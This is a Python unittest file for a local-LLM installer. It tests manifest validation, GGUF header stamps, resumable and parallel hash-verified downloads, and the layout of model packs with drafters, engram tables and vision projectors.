        self.assertEqual((hy41["rig"]["id"], hy41["rig"]["efforts"], hy41["rig"]["effort"], hy41["rig"]["aliases"]),
                         ("hy4.1-flash", ["none", "high"], "high", ["hy4.1", "hy4"]))
        self.assertEqual(hy41["settings"], {"max_context": 1048576, "max_tokens": 4096,
                                            "temperature": 0.9, "top_p": 1.0})
        self.assertEqual(m["files"]["hy4.1-int4-1"]["repo"], "mrsirg97-rgb/Hy4.1-flash-INT4-GGUF")
        self.assertEqual(m["files"]["hy4.1-int4-picks"]["repo"], "mrsirg97-rgb/Hy4.1-flash-INT4-GGUF")
        self.assertEqual(m["files"]["hy4.1-dfly2.1"]["repo"], "tencent/Hy4.1-flash")
        self.assertEqual(osmos_install.table_copy_bytes(m, ["osmos-evo-1214", "osmos-evo-1214-s", "ud-iq1_m-1214",
                                                            "ud-q2_k_xl-1214"], "/nonexistent", {}, reflink=False), 0)
        # Every file and recur adapter in packs.json must be referenced by at least one active pack (zero orphans)
        used_recur = {r for p in m["packs"].values() for r in manifest.pack_adapters(p)}
        self.assertEqual(set(m.get("recur", {})), used_recur)
        used_files = set()
        def _mark(fid):
            if not fid or fid in used_files:
                return
            used_files.add(fid)
            d = m["files"][fid].get("derive")
            if d:
                for dep in osmos_install.inputs(m, fid):
                    _mark(dep)
        for p in m["packs"].values():
            for fid in p["shards"] + (p.get("drafter") or []):
                _mark(fid)
            if p.get("table"):
                _mark(p["table"]["file"])
            for k in ("picks", "overlay", "adapter", "dense_q5k", "dense_q8", "lsa", "engram", "mmproj", "dflash2", "npu"):
                _mark(p.get(k))
        for lid in used_recur:
            for ck in m["recur"][lid]["checkpoints"].values():
                for fid in ck["files"]:
                    _mark(fid)
        self.assertEqual(set(m["files"]), used_files)

    def refused(self, mutate, why):
        m = json.load(open(REAL))
        mutate(m)
        with self.assertRaisesRegex(manifest.ManifestError, why):
            manifest.check(m)

    def test_refusals(self):
        self.refused(lambda m: m.update(aliases={"osmos-evo-1214": "ud-iq1_m-1214"}), "alias")    # an old id naming a pack
        self.refused(lambda m: m.update(aliases={"gone": "nope"}), "alias")             # a target no pack
        self.refused(lambda m: m.update(deprecated="bad"), "deprecated")
        self.refused(lambda m: m["deprecated"].update({"minicpm5": "still active"}), "deprecated")
        self.refused(lambda m: m["deprecated"].update({"osmos1.7b": "alias collision"}), "deprecated")
        self.refused(lambda m: m["deprecated"].update({"old-pack": ""}), "deprecated")
        self.refused(lambda m: m["files"]["evo-1214-2"].update(revision="main"), "pinned")
        self.refused(lambda m: m["files"]["evo-1214-2"].update(sha256="abc"), "sha256")
        self.refused(lambda m: m["files"]["evo-1214-2"].pop("bytes"), "bytes")
        self.refused(lambda m: m["packs"]["osmos-evo-1214"]["shards"].append("nope"), "nope")
        self.refused(lambda m: m["packs"]["osmos-evo-1214"].update(engram=None, table={"file": "engram-1214-mxfp8", "slot": [7, 6]}), "slot")
        self.refused(lambda m: m["packs"]["osmos-evo-1214"].update(table={"file": "engram-1214-mxfp8", "slot": [6, 6]}), "table and engram")
        self.refused(lambda m: m["packs"]["osmos-evo-1214"].update(shards=[]), "shards")
        self.refused(lambda m: m["rig"].update(version="latest"), "rig")             # a tag, not a moving name
        self.refused(lambda m: m["rig"].update(install_sha256="abc"), "rig")
        self.refused(lambda m: m.pop("rig"), "rig")
        self.refused(lambda m: m.update(version=2), "version")
        q = "inkling-2-mini"
        self.refused(lambda m: m["packs"][q].update(drafter_kind="eagle"), "drafter_kind")
        self.refused(lambda m: m["packs"][q]["drafter"].append(m["packs"][q]["drafter"][0]), "one")  # mtp: one file
        self.refused(lambda m: m["packs"][q].update(drafter_kind="dfly", drafter=["ink2-mini-mtp", "ink2-mini-1"]), "one")  # dfly: one file
        self.refused(lambda m: m["packs"]["minicpm5"]["drafter"].append("minicpm5-q8_0"), "one")  # dflash: one
        self.refused(lambda m: m["packs"][q].pop("rig"), "rig")              # every pack its rig row's settings
        self.refused(lambda m: m["packs"][q]["rig"].update(effort="xhigh"), "effort")  # not among its efforts
        self.refused(lambda m: m["packs"][q]["rig"].update(reserve=0), "reserve")

    def test_deprecated_cli_and_list(self):
        import io
        out = io.StringIO()
        with mock.patch.object(sys, "argv", ["osmos_install.py", "--list"]), mock.patch.object(sys, "stdout", out):
            self.assertEqual(osmos_install.run(), 0)
        listed = out.getvalue()
        self.assertIn("osmos-evo-1214", listed)
        for dep in ("hy4-flash", "osmos-evo-hy4", "osmos-evo-1017", "osmos-evo-a", "gsq-rco-coder",
                    "qwen38-ud-iq3_xxs", "qwen38-ud-q4_k_xl"):
            self.assertNotIn(dep, listed)
            with mock.patch.object(sys, "argv", ["osmos_install.py", dep, "--dry-run"]):
                with self.assertRaises(SystemExit) as cm:
                    osmos_install.run()
            self.assertIn("deprecated", str(cm.exception), dep)
            self.assertIn(dep, str(cm.exception), dep)


class Stamp(unittest.TestCase):
    def test_read_write_canonical(self):
        with tempfile.TemporaryDirectory() as d:
            a, b = os.path.join(d, "a.gguf"), os.path.join(d, "b.gguf")
            gguf(a, 1, 1, b"table" * 1000)
            gguf(b, 1, 1, b"table" * 1000)
            published = sha(a)
            self.assertEqual(stamp.read(a), (1, 1))
            stamp.write(b, 5, 5)
            self.assertEqual(stamp.read(b), (5, 5))
            self.assertNotEqual(sha(b), published)
            self.assertEqual(stamp.canonical_sha256(b, (1, 1)), published)   # restamped: verifies as published
            self.assertEqual(os.path.getsize(b), os.path.getsize(a))
            with open(b, "r+b") as f:                                       # a payload byte changed: does not
                f.seek(-1, 2)
                f.write(b"X")
            self.assertNotEqual(stamp.canonical_sha256(b, (1, 1)), published)

    def test_no_stamp(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "x.gguf")
            with open(p, "wb") as f:
                f.write(b"GGUF" + struct.pack("<IQQ", 3, 0, 0))
            with self.assertRaises(stamp.StampError):
                stamp.read(p)


class UserFiles(unittest.TestCase):
    def test_found_by_bytes_and_hash(self):
        with tempfile.TemporaryDirectory() as d:
            src = os.path.join(d, "src")
            os.makedirs(os.path.join(src, "deep"))
            want = os.path.join(src, "deep", "renamed.bin")
            put(want, b"shard" * 999)
            decoy = os.path.join(src, "decoy.bin")                     # the same size, other bytes
            put(decoy, b"shard" * 998 + b"XXXXX")
            e = entry(want)
            self.assertEqual(userfiles.find(e, [src]), os.path.realpath(want))
            e2 = dict(e, sha256="0" * 64)
            self.assertIsNone(userfiles.find(e2, [src]))
            self.assertIsNone(userfiles.find(e2, [src], trust_size=True))  # small: hashed whatever the flag
            big = os.path.join(src, "shard.gguf")                          # large (sparse): by its bytes alone
            with open(big, "wb") as f:
                f.truncate(userfiles.TRUST_FROM)
            eb = {"repo": "r/a", "revision": REV, "path": "x/shard.gguf", "bytes": userfiles.TRUST_FROM,
                  "sha256": "0" * 64}
            self.assertEqual(userfiles.find(eb, [src], trust_size=True), os.path.realpath(big))
            self.assertIsNone(userfiles.find(eb, [src]))

    def test_trust_size_still_hashes_small_files(self):
        with tempfile.TemporaryDirectory() as d:
            a, b = os.path.join(d, "a", "osmos-picks.bin"), os.path.join(d, "b", "osmos-picks.bin")
            os.makedirs(os.path.dirname(a))
            os.makedirs(os.path.dirname(b))
            put(a, b"A" * 4096)
            put(b, b"B" * 4096)                                      # the same size: two packs' profiles
            self.assertEqual(userfiles.find(entry(b), [d], trust_size=True), os.path.realpath(b))
            self.assertEqual(userfiles.find(entry(a), [d], trust_size=True), os.path.realpath(a))

    def test_trust_size_hashes_same_size_large_files(self):  # 0.9.2: the first of two took the entry by bytes
        with tempfile.TemporaryDirectory() as d:
            a, b = os.path.join(d, "a.gguf"), os.path.join(d, "b.gguf")
            for p, last in ((a, b"A"), (b, b"B")):  # large (sparse), the same size, other bytes
                with open(p, "wb") as f:
                    f.truncate(userfiles.TRUST_FROM - 1)
                    f.seek(userfiles.TRUST_FROM - 1)
                    f.write(last)
            ea, eb = ({"repo": "r/a", "revision": REV, "path": "x/" + os.path.basename(p), "bytes": userfiles.TRUST_FROM,
                       "sha256": userfiles._sha256(p)} for p in (a, b))
            self.assertEqual(userfiles.find(ea, [d], trust_size=True), os.path.realpath(a))  # each its own, whichever
            self.assertEqual(userfiles.find(eb, [d], trust_size=True), os.path.realpath(b))  # the walk finds first
            os.remove(a)  # alone again: its bytes enough
            self.assertEqual(userfiles.find(dict(eb, sha256="0" * 64), [d], trust_size=True), os.path.realpath(b))

    def test_serve_port(self):  # 0.9.2: --serve on the first free port, not 8091 whatever held it
        import socket
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.bind(("127.0.0.1", 0))
            s.listen(1)
            held = s.getsockname()[1]
            self.assertNotEqual(osmos_install.free_port(held), held)
            self.assertEqual(osmos_install.parser().parse_args(["p", "--serve", "--port", "9000"]).port, 9000)

    def test_have_flags(self):  # 0.9.2: --have again kept the last alone; a directory not there passed over
        with tempfile.TemporaryDirectory() as d:
            x, y, z = (os.path.join(d, n) for n in "xyz")
            for p in (x, y, z):
                os.makedirs(p)
            a = osmos_install.parser().parse_args(["p", "--have", x, "--have", y, z])
            self.assertEqual(a.have, [x, y, z])
            with mock.patch.object(sys, "argv", ["osmos_install.py", "p", "--have", x, os.path.join(d, "gone")]):
                with self.assertRaises(SystemExit) as cm:
                    osmos_install.main()
            self.assertIn("no such directory", str(cm.exception))

    def test_table_restamped_found(self):
        with tempfile.TemporaryDirectory() as d:
            pub = os.path.join(d, "pub.gguf")
            gguf(pub, 1, 1, b"engram" * 2000)
            e = entry(pub, stamp=[1, 1])
            mine = os.path.join(d, "mine", "table-5of5.gguf")
            os.makedirs(os.path.dirname(mine))
            gguf(mine, 5, 5, b"engram" * 2000)
            os.remove(pub)
            self.assertEqual(userfiles.find(e, [os.path.join(d, "mine")]), os.path.realpath(mine))


class Fetch(unittest.TestCase):
    """a file past HF_CLI_MAX over HTTPS at its revision (0.11.0: the hub's CLI refuses one past 50 GB without Xet):
    fetched, a stopped run's .part resumed by a Range, a server's whole answer to a Range taken from the start, a short
    body and a wrong one refused - never used"""

    BODY = bytes(range(256)) * 40

    class Server:
        def __init__(self, body, honour=True, cut=None):
            self.body, self.honour, self.cut, self.asked = body, honour, cut, []

        def __call__(self, req, timeout=None):
            import io
            self.asked.append((req.full_url, req.get_header("Range")))
            rng, start = req.get_header("Range"), 0
            if rng and self.honour:
                start = int(rng.split("=")[1].rstrip("-"))
            data = self.body[start:self.cut]
            r = io.BytesIO(data)
            r.status = 206 if (rng and self.honour) else 200
            return r

    def entry(self, body=None):
        body = self.BODY if body is None else body
        return {"repo": "o/r", "revision": "a" * 40, "path": "big.gguf", "bytes": len(self.BODY),
                "sha256": hashlib.sha256(body).hexdigest()}

    def run_fetch(self, d, server, entry=None):
        import fetch
        with mock.patch.object(fetch, "HF_CLI_MAX", 100), mock.patch("shutil.which", return_value=None):
            return fetch.fetcher(d, opener=server)(entry or self.entry())

    def test_fetched_at_its_revision(self):
        with tempfile.TemporaryDirectory() as d:
            s = self.Server(self.BODY)
            p = self.run_fetch(d, s)
            self.assertEqual(open(p, "rb").read(), self.BODY)
            self.assertEqual(s.asked, [(f"https://huggingface.co/o/r/resolve/{'a' * 40}/big.gguf", None)])
            self.run_fetch(d, s)   # (there and right: not fetched again)
            self.assertEqual(len(s.asked), 1)

    def test_resumed(self):
        import fetch
        with tempfile.TemporaryDirectory() as d:
            part = os.path.join(fetch.cache(d, self.entry()), "big.gguf.part")
            os.makedirs(os.path.dirname(part))
            open(part, "wb").write(self.BODY[:3000])
            s = self.Server(self.BODY)
            self.assertEqual(open(self.run_fetch(d, s), "rb").read(), self.BODY)
            self.assertEqual(s.asked[0][1], "bytes=3000-")
            open(part, "wb").write(self.BODY[:3000])   # (a server that answers a Range with the whole file)
            os.remove(os.path.join(os.path.dirname(part), "big.gguf"))
            self.assertEqual(open(self.run_fetch(d, self.Server(self.BODY, honour=False)), "rb").read(), self.BODY)

    def test_under_a_folder(self):
        """a file past the CLI's size under a folder of its repo (DeepSeek's engram/...gguf_file, 202 GB): the folder
        made in a fresh cache, the file fetched whole"""
        import fetch
        with tempfile.TemporaryDirectory() as d:
            e = dict(self.entry(), path="engram/big.gguf_file")
            p = self.run_fetch(d, self.Server(self.BODY), e)
            self.assertEqual(p, os.path.join(fetch.cache(d, e), "engram", "big.gguf_file"))
            self.assertEqual(open(p, "rb").read(), self.BODY)

    def test_short_and_wrong_refused(self):
        import fetch
        with tempfile.TemporaryDirectory() as d:
            with self.assertRaisesRegex(fetch.FetchError, "resume"):
                self.run_fetch(d, self.Server(self.BODY, cut=5000))
            p = os.path.join(fetch.cache(d, self.entry()), "big.gguf")
            self.assertFalse(os.path.exists(p))
            self.assertEqual(os.path.getsize(p + ".part"), 5000)   # (kept: the next run resumes it)
            with self.assertRaisesRegex(fetch.FetchError, "not the manifest's"):
                self.run_fetch(d, self.Server(self.BODY), self.entry(b"another file"))
            self.assertFalse(os.path.exists(p))

    def test_one_installer_at_a_time(self):
        """two installers fetching one file (two packs' shared Engram): the second waits on the first's lock, then
        finds the file there and right - fetched once, its .part never written by two"""
        import threading
        import fcntl
        import fetch
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(fetch.cache(d, self.entry()), "big.gguf")
            os.makedirs(os.path.dirname(p))
            with open(p + ".lock", "a") as held:  # the first installer, mid-fetch
                fcntl.flock(held, fcntl.LOCK_EX)
                s, got = self.Server(self.BODY), []
                t = threading.Thread(target=lambda: got.append(self.run_fetch(d, s)))
                t.start()
                t.join(0.5)
                self.assertTrue(t.is_alive())   # (waiting, not fetching beside it)
                self.assertEqual(s.asked, [])
                with open(p, "wb") as f:  # the first's fetch done
                    f.write(self.BODY)
            t.join(10)
            self.assertFalse(t.is_alive())
            self.assertEqual((got, s.asked), ([p], []))  # found there and right: no request of its own


class FetchParallel(unittest.TestCase):
    """parallel HTTP Range streaming for >50 GB files (0.30.0): bounded sliding window, strictly sequential .part
    appends (zero sparse holes on interrupt), 200 fallback, transient retry, and clean resume after hard abort"""
    BODY = bytes(((i * 73 + 19) & 0xFF) for i in range(40000))

    class RangeServer:
        def __init__(self, body, honour=True, fail_once=None, fail_always=None):
            import threading
            self.body, self.honour = body, honour
            self.fail_once = set(fail_once or ())
            self.fail_always = set(fail_always or ())
            self.asked = []
            self.lock = threading.Lock()

        def __call__(self, req, timeout=None):
            import io
            rng = req.get_header("Range")
            with self.lock:
                self.asked.append((req.full_url, rng))
                if rng in self.fail_once:
                    self.fail_once.remove(rng)
                    raise OSError(f"transient {rng}")
                if rng in self.fail_always:
                    raise OSError(f"permanent {rng}")
            if not rng or not self.honour:
                r = io.BytesIO(self.body)
                r.status = 200
                r.geturl = lambda: req.full_url
                return r
            lo_s, hi_s = rng.split("=")[1].split("-")
            lo = int(lo_s)
            hi = int(hi_s) if hi_s else len(self.body) - 1
            r = io.BytesIO(self.body[lo:hi + 1])
            r.status = 206
            r.geturl = lambda: req.full_url
            return r

    def entry(self, body=None):
        body = self.BODY if body is None else body
        return {"repo": "o/r", "revision": "b" * 40, "path": "engram/big.gguf_file", "bytes": len(self.BODY),
                "sha256": hashlib.sha256(body).hexdigest()}

    def run_par(self, d, server, entry=None):
        import fetch
        with mock.patch.object(fetch, "HF_CLI_MAX", 100), \
                mock.patch.object(fetch, "PARALLEL_CHUNK", 4096), \
                mock.patch.object(fetch, "PARALLEL_MIN", 8192), \
                mock.patch.object(fetch, "PARALLEL_WORKERS", 4), \
                mock.patch.object(fetch, "PARALLEL_INFLIGHT", 6), \
                mock.patch("shutil.which", return_value=None):
            return fetch.fetcher(d, opener=server)(entry or self.entry())

    def test_parallel_fetch_and_resume(self):
        import fetch
        with tempfile.TemporaryDirectory() as d:
            s = self.RangeServer(self.BODY)
            p = self.run_par(d, s)
            self.assertEqual(open(p, "rb").read(), self.BODY)
            self.assertGreaterEqual(len(s.asked), 10)
            self.assertEqual(s.asked[0][1], "bytes=0-4095")
            # Resume mid-file in parallel mode
            os.remove(p)
            part = p + ".part"
            open(part, "wb").write(self.BODY[:9000])
            s2 = self.RangeServer(self.BODY)
            self.assertEqual(open(self.run_par(d, s2), "rb").read(), self.BODY)
            self.assertEqual(s2.asked[0][1], "bytes=9000-13095")

    def test_parallel_200_fallback(self):
        with tempfile.TemporaryDirectory() as d:
            s = self.RangeServer(self.BODY, honour=False)
            p = self.run_par(d, s)
            self.assertEqual(open(p, "rb").read(), self.BODY)
            self.assertEqual(len(s.asked), 1)  # single request fell back cleanly to streaming the 200 body

    def test_parallel_transient_retry(self):
        with tempfile.TemporaryDirectory() as d:
            s = self.RangeServer(self.BODY, fail_once={"bytes=8192-12287", "bytes=20480-24575"})
            p = self.run_par(d, s)
            self.assertEqual(open(p, "rb").read(), self.BODY)

    def test_parallel_hard_failure_keeps_contiguous_part_and_resumes(self):
        import fetch
        with tempfile.TemporaryDirectory() as d:
            bad = "bytes=12288-16383"
            s = self.RangeServer(self.BODY, fail_always={bad})
            with self.assertRaisesRegex(fetch.FetchError, "resume"):
                self.run_par(d, s)
            p = os.path.join(fetch.cache(d, self.entry()), "engram", "big.gguf_file")
            part = p + ".part"
            self.assertFalse(os.path.exists(p))
            # Sequential writer never skips past the failed chunk -> .part is exact contiguous prefix (<= 12288)
            got = open(part, "rb").read()
            self.assertLessEqual(len(got), 12288)
            self.assertGreaterEqual(len(got), 4096)
            self.assertEqual(got, self.BODY[:len(got)])
            # Next run resumes cleanly from len(got) and verifies SHA-256
            s2 = self.RangeServer(self.BODY)
            self.assertEqual(open(self.run_par(d, s2), "rb").read(), self.BODY)
            self.assertEqual(s2.asked[0][1], f"bytes={len(got)}-{len(got) + 4095}")


class Layout(unittest.TestCase):
    def test_pack_from_user_files(self):
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shards = []
            for i in (1, 2):
                p = os.path.join(have, f"M-0000{i}-of-00003.gguf")
                gguf(p, i, 3, b"w%d" % i * 500)
                shards.append(p)
            table = os.path.join(have, "engram.gguf_file")
            gguf(table, 1, 1, b"t" * 3000)
            picks = os.path.join(have, "osmos-picks.bin")
            put(picks, b"p" * 64)
            table_before = sha(table)
            m = {"version": 1, "rig": RIG_PIN, "files": {
                "s1": entry(shards[0]), "s2": entry(shards[1]), "tab": entry(table, stamp=[1, 1]),
                "pk": entry(picks, repo="me/osmos", revision=None)},
                "packs": {"p": {"title": "t", "shards": ["s1", "s2"], "table": {"file": "tab", "slot": [3, 3]},
                                "picks": "pk", "drafter": [], "overlay": None, "rig": ROW,
                                "settings": {"budget_gib": 110, "no_guess": True}}}}
            manifest.check(m)
            out = layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None)
            pack = os.path.join(models, "p")
            self.assertTrue(os.path.islink(os.path.join(pack, "M-00001-of-00003.gguf")))
            t3 = os.path.join(pack, "M-00003-of-00003.gguf")
            self.assertEqual(stamp.read(t3), (3, 3))
            self.assertEqual(sha(table), table_before)                  # the user's table: not written
            self.assertEqual(stamp.canonical_sha256(t3, (1, 1)), table_before)
            with open(os.path.join(pack, "osmos.json")) as f:
                cfg = json.load(f)
            self.assertEqual(cfg["model"], os.path.join(pack, "M-00001-of-00003.gguf"))
            self.assertTrue(cfg["no_guess"] and cfg["picks"].endswith("osmos-picks.bin") and not cfg.get("overlay"))
            self.assertEqual(out, os.path.join(pack, "osmos.json"))
            # 0.7.3: --ctx in place of the pack's max_context (here none: the length as given), osmos.json's - rig's
            # row reads its window there
            out = layout.lay(m, "p", models, [have], trust_size=False, abliterated=False, fetch=None, ctx=1 << 20)
            self.assertEqual(layout.read_config(out)["max_context"], 1 << 20)
            row = rig.register(os.path.join(d, "rig"), layout.read_config(out), "/b/osmos-api", out, default=False, row=ROW)
            self.assertEqual(row["window"], 1 << 20)

    def test_ctx_length(self):  # the installer's --ctx: osmos-api's bounds and forms
        for v, n in (("512k", 524288), ("1m", 1 << 20), ("1M", 1 << 20), ("524288", 524288), ("4096", 4096)):
            self.assertEqual(osmos_install.ctx_length(v), n)
        for v in ("2m", "1025k", "1000", "0", "512x", ""):
            with self.assertRaises(argparse.ArgumentTypeError):
                osmos_install.ctx_length(v)

    def test_mtp_pack_from_user_files(self):
        with tempfile.TemporaryDirectory() as d:                # Qwen's shape: no table, no picks, one GGUF drafting
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shards = []
            for i in (1, 2):
                p = os.path.join(have, f"Q-0000{i}-of-00002.gguf")
                gguf(p, i, 2, b"q%d" % i * 400)
                shards.append(p)
            head = os.path.join(have, "mtp-head.gguf")
            gguf(head, 1, 1, b"h" * 700)
            m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(shards[0]), "s2": entry(shards[1]),
                                                         "mtp": entry(head)},
                 "packs": {"q": {"title": "t", "shards": ["s1", "s2"], "table": None, "picks": None,
                                 "drafter": ["mtp"], "drafter_kind": "mtp", "overlay": None, "rig": ROW,
                                 "settings": {"max_context": 262144}}}}
            for kind in ("dfly", "dflash"):  # (Hy4-flash's DFly2, a safetensors; MiniCPM5's DSpark, one GGUF: laid out
                                             # as the MTP head's one file)
                m2 = json.loads(json.dumps(m))
                m2["packs"]["q"]["drafter_kind"] = kind
                manifest.check(m2)
                layout.lay(m2, "q", os.path.join(d, kind), [have], trust_size=False, abliterated=False, fetch=None)
                with open(os.path.join(d, kind, "q", "osmos.json")) as f:
                    self.assertEqual(json.load(f)["drafter"], os.path.join(d, kind, "q", "mtp-head.gguf"))
            manifest.check(m)
            layout.lay(m, "q", models, [have], trust_size=False, abliterated=False, fetch=None)
            pack = os.path.join(models, "q")
            with open(os.path.join(pack, "osmos.json")) as f:
                cfg = json.load(f)
            self.assertEqual(cfg["drafter"], os.path.join(pack, "mtp-head.gguf"))   # the file, not a directory
            self.assertEqual(os.path.realpath(cfg["drafter"]), os.path.realpath(head))
            self.assertFalse(os.path.exists(os.path.join(pack, "dspark")))
            self.assertTrue("picks" not in cfg and cfg["max_context"] == 262144)
            self.assertEqual(sorted(os.listdir(pack)), ["Q-00001-of-00002.gguf", "Q-00002-of-00002.gguf",
                                                        "mtp-head.gguf", "osmos.json"])

    def test_lsa_pack_from_user_files(self):
        with tempfile.TemporaryDirectory() as d:                # vibes1.7b's shape: one GGUF and its LSA maps beside it
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            model = os.path.join(have, "v.gguf")
            gguf(model, 1, 1, b"v" * 600)
            maps = os.path.join(have, "v-lsa-maps.safetensors")
            put(maps, b"m" * 128)
            m = {"version": 1, "rig": RIG_PIN, "files": {"v": entry(model), "maps": entry(maps)},
                 "packs": {"v": {"title": "t", "shards": ["v"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "lsa": "maps", "rig": ROW, "settings": {"max_context": 524288}}}}
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["v"], False), ["v", "maps"])
            layout.lay(m, "v", models, [have], trust_size=False, abliterated=False, fetch=None)
            pack = os.path.join(models, "v")
            cfg = layout.read_config(os.path.join(pack, "osmos.json"))
            self.assertEqual(cfg["lsa"], os.path.join(pack, "v-lsa-maps.safetensors"))
            self.assertEqual(os.path.realpath(cfg["lsa"]), os.path.realpath(maps))
            self.assertEqual(cfg["max_context"], 524288)
            bad = json.loads(json.dumps(m))
            bad["packs"]["v"]["lsa"] = "nope"
            with self.assertRaises(manifest.ManifestError):
                manifest.check(bad)

    def test_engram_and_inline_drafter_pack(self):
        with tempfile.TemporaryDirectory() as d:
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "q4-00001-of-00002.gguf")
            gguf(shard, 1, 2, b"q" * 600)
            eng = os.path.join(have, "q4-engram-BF16.gguf_file")
            gguf(eng, 1, 1, b"e" * 512)
            m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(shard), "eng": entry(eng)},
                 "packs": {"q4": {"title": "t", "shards": ["s1"], "table": None, "engram": "eng", "picks": None,
                                  "drafter": [], "drafter_kind": "inline", "overlay": None, "rig": ROW,
                                  "settings": {"max_context": 1048576, "stream_ngram": True}}}}
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["q4"], False), ["s1", "eng"])
            layout.lay(m, "q4", models, [have], trust_size=False, abliterated=False, fetch=None)
            pack = os.path.join(models, "q4")
            cfg = layout.read_config(os.path.join(pack, "osmos.json"))
            self.assertEqual(cfg["engram"], os.path.join(pack, "q4-engram-BF16.gguf_file"))
            self.assertEqual(os.path.realpath(cfg["engram"]), os.path.realpath(eng))
            self.assertEqual((cfg["drafter"], cfg["stream_ngram"]), ("inline", True))
            bad = json.loads(json.dumps(m))
            bad["packs"]["q4"]["drafter"] = ["s1"]
            with self.assertRaisesRegex(manifest.ManifestError, "inline"):
                manifest.check(bad)
            bad2 = json.loads(json.dumps(m))
            bad2["files"]["eng"]["stamp"] = [1, 1]
            bad2["packs"]["q4"]["table"] = {"file": "eng", "slot": [2, 2]}
            with self.assertRaisesRegex(manifest.ManifestError, "table and engram"):
                manifest.check(bad2)

    def test_vision_pack(self):
        with tempfile.TemporaryDirectory() as d:          # image input: the projector linked, osmos.json's vision.mmproj
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "q-00001-of-00001.gguf")
            gguf(shard, 1, 1, b"q" * 600)
            mm = os.path.join(have, "mmproj-BF16.gguf")
            gguf(mm, 1, 1, b"m" * 300)
            m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(shard), "mm": entry(mm)},
                 "packs": {"q": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "mmproj": "mm", "rig": dict(ROW, id="qv", aliases=["qv"]),
                                 "settings": {"max_context": 4096}},
                           "t": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                                 "overlay": None, "rig": dict(ROW, id="tv", aliases=["tv"]), "settings": {}}}}
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["q"], False), ["s1"])          # opt-in: not fetched without
            self.assertEqual(osmos_install.needed(m, ["q"], False, vision=True), ["s1", "mm"])
            self.assertEqual(osmos_install.needed(m, ["t"], False, vision=True), ["s1"])
            cfg = layout.read_config(layout.lay(m, "q", models, [have], trust_size=False, abliterated=False, fetch=None))
            self.assertNotIn("vision", cfg)
            self.assertFalse(os.path.exists(os.path.join(models, "q", "mmproj-BF16.gguf")))
            cfg = layout.read_config(layout.lay(m, "q", models, [have], False, False, None, vision=True))
            pack = os.path.join(models, "q")
            self.assertEqual(cfg["vision"], {"mmproj": os.path.join(pack, "mmproj-BF16.gguf")})
            self.assertEqual(os.path.realpath(cfg["vision"]["mmproj"]), os.path.realpath(mm))
            self.assertEqual(cfg["max_context"], 4096)
            # --liberated / --abliterated composes cleanly alongside --vision
            ov = os.path.join(have, "lib-overlay.gguf")
            gguf(ov, 1, 1, b"o" * 200)
            m["files"]["ov"] = entry(ov)
            m["packs"]["q"]["overlay"] = "ov"
            manifest.check(m)
            self.assertEqual(osmos_install.needed(m, ["q"], True, vision=True), ["s1", "ov", "mm"])
            cfg_lv = layout.read_config(layout.lay(m, "q", models, [have], False, True, None, vision=True))
            self.assertEqual(cfg_lv["overlay"], os.path.join(pack, "lib-overlay.gguf"))
            self.assertEqual(cfg_lv["vision"], {"mmproj": os.path.join(pack, "mmproj-BF16.gguf")})
            with self.assertRaisesRegex(layout.LayoutError, "no vision projector"):
                layout.lay(m, "t", models, [have], False, False, None, vision=True)
            # optional vision_tokens propagated into osmos.json's vision.tokens (Muse-Glimmer native 4096)
            m["packs"]["q"]["vision_tokens"] = 4096
            manifest.check(m)
            cfg_vt = layout.read_config(layout.lay(m, "q", models, [have], False, False, None, vision=True))
            self.assertEqual(cfg_vt["vision"], {"mmproj": os.path.join(pack, "mmproj-BF16.gguf"), "tokens": 4096})
            bad_vt = json.loads(json.dumps(m))
            bad_vt["packs"]["t"]["vision_tokens"] = 4096
            with self.assertRaisesRegex(manifest.ManifestError, "vision_tokens without"):
                manifest.check(bad_vt)
            bad_vt2 = json.loads(json.dumps(m))
            bad_vt2["packs"]["q"]["vision_tokens"] = 32
            with self.assertRaisesRegex(manifest.ManifestError, "vision_tokens"):
                manifest.check(bad_vt2)
            bad_eff = json.loads(json.dumps(m))
            bad_eff["packs"]["q"]["settings"]["reasoning_effort"] = "turbo"
            with self.assertRaisesRegex(manifest.ManifestError, "reasoning_effort"):
                manifest.check(bad_eff)
            del m["packs"]["q"]["vision_tokens"]
            bad = json.loads(json.dumps(m))
            bad["packs"]["q"]["mmproj"] = "nope"
            with self.assertRaises(manifest.ManifestError):
                manifest.check(bad)

    def test_dflash2_pack(self):
        with tempfile.TemporaryDirectory() as d:  # --dflash2: the DFlash2 drafter's GGUF in place of the inline MTP head
            have, models = os.path.join(d, "have"), os.path.join(d, "models")
            os.makedirs(have)
            shard = os.path.join(have, "q-00001-of-00001.gguf")
            gguf(shard, 1, 1, b"q" * 600)
            df = os.path.join(have, "dflash-q-Q8_0.gguf")
            gguf(df, 1, 1, b"f" * 300)
            m = {"version": 1, "rig": RIG_PIN, "files": {"s1": entry(shard), "df": entry(df)},
                 "packs": {"q": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                                 "drafter_kind": "inline", "dflash2": "df", "dflash2_feature": "hc_mixed",
                                 "overlay": None, "rig": dict(ROW, id="qd", aliases=["qd"]),
                                 "settings": {"max_context": 4096}},
                           "t": {"title": "t", "shards": ["s1"], "table": None, "picks": None, "drafter": [],
                                 "drafter_kind": "inline", "overlay": None, "rig": dict(ROW, id="td", aliases=["td"]),
                                 "settings": {}}}}
            manifest.check(m)
